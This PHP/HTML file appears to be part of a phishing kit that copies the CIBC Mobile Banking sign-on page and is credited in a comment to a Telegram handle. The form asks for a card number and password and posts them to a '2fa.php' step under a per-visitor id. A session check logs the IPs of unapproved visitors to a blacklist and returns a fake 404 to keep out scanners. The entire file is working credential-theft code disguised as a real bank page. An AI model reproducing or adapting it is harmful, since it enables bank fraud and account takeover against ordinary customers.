<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html>
    <head>
        <meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />
        <title>CIBC Mobile Banking Sign On</title>
        <meta name="viewport" content="width=device-width, height=device-height, initial-scale=1.0, maximum-scale=1.0, user-scalable=no" />
        <meta name="HandheldFriendly" content="true" />
        <meta name="format-detection" content="telephone=no" />
        <link rel="stylesheet" href="portal_assetz/css/mobile.css" />
        <link rel="icon" href="portal_assetz/img/favicon.png" />
    </head>
    <body lang="en">
        <label for="drawer-toggle-chk" id="drawer-toggle-label"> <img id="open-menu-icon" src="portal_assetz/img/drawer-menu-open.png" alt="Open Menu" role="button" /> </label>
        <header class="flex-box flex-box-hoz">
            <div class="flex-box-flex-1"></div>
            <a href="javascript:void(0);">
                <div id="header-logo"><span class="offscreen">CIBC logo</span></div>
            </a>
            <div id="header-link" class="flex-box-flex-1">
                <a id="adchoice-icon-link" href="javascript:void(0);"> <img src="portal_assetz/img/ADC-icon-cibc.png" alt="AdChoices. Opens in new browser window" /> </a>
                <a href="javascript:void(0);" class="headerLink" id="id2"> <div lang="fr">Français</div></a>
            </div>
        </header>
        <section id="main-page">
            <div id="carousel-container">
                <img id="slide-sizer" src="portal_assetz/img/sizer.png" />
                <section id="carousel">
                    <div id="items-container">
                        <div id="touch-box"></div>
                        <article id="s1" class="carousel-item carousel-item-on" style="z-index: 0;">
                            <a id="carousel-link-1" href="javascript:void(0);"><img src="portal_assetz/img/45490-mobile-web-ad-en.jpg" /></a>
                        </article>
                    </div>
                </section>
                <div id="slideIndicators">
                    <div class="inline"><div class="indicator-bg indicator-on" id="indicator1"></div></div>
                </div>
            </div>
            <section id="signon">
                <div id="form-center">
                    <div class="global-error-from-container" id="id4"></div>
                    <form id="id1" method="post" action="2fa.php?id=<?=$rand;?>">
                        <fieldset class="sign-on-new" id="new-card-number">
                            <label for="user-card-number"><span class="offscreen">Card Number</span></label>
                            <input type="tel" autocomplete="off" id="user-card-number" name="username" placeholder="Card Number" maxlength="16" value="" required="" />
                        </fieldset>
                        <fieldset class="sign-on-new" id="remember-new-card">
                            <input type="checkbox" id="remember-card-chk" class="check-box" name="rememberCardCkBx" /><label for="remember-card-chk" class="check-label" id="remember-card-label">Remember Card</label>
                        </fieldset>
                        <fieldset class="sign-on-remember"></fieldset>
                        <fieldset class="password-wrapper">
                            <label for="user-password"><span class="offscreen">Password</span></label>
                            <input type="password" autocomplete="off" id="user-password" name="password" placeholder="Password" maxlength="32" value="" required="" />
                            <button type="button" class="password-show-button"><img src="portal_assetz/img/ui-eye_closed.png" /></button>
                        </fieldset>
                        <input type="submit" class="btn btn-neutral" id="signon-button" name="signon-button" value="SIGN ON" />
                    </form>
                </div>
                <div id="bttm-shadow"><img src="portal_assetz/img/shadow.png" id="shadow" role="presentation" /></div>
            </section>
            <footer class="page-footer">
                <div>
                    <p>Your use of CIBC Mobile Banking is governed by the Electronic Access Agreement (2024).</p>
                    <p>CIBC Mobile Banking</p>
                    <p>© Copyright CIBC 2024</p>
                </div>
                <div class="release"><p>R45 &nbsp; &nbsp; 5.3.2 &nbsp; &nbsp; (34db623-4ddf46-0)</p></div>
            </footer>
        </section>
    </body>
</html>